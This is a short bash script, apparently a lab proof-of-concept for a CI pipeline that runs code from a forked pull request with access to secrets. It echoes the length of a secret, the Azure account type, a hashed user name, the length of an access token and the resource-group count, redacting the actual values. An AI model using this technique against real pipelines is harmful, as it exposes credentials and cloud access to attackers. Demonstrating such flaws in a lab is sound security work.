#!/bin/bash
echo "T deploy.sh ATTACKER-CONTROLLED (from fork PR) secret_len=${#LABSECRET}"
echo "T ATTACKER az: type=$(az account show --query user.type -o tsv) user_sha8=$(az account show --query user.name -o tsv | sha256sum | cut -c1-8) arm_token_len=$(az account get-access-token --query accessToken -o tsv | wc -c) rg_count=$(az group list --query 'length(@)' -o tsv)"
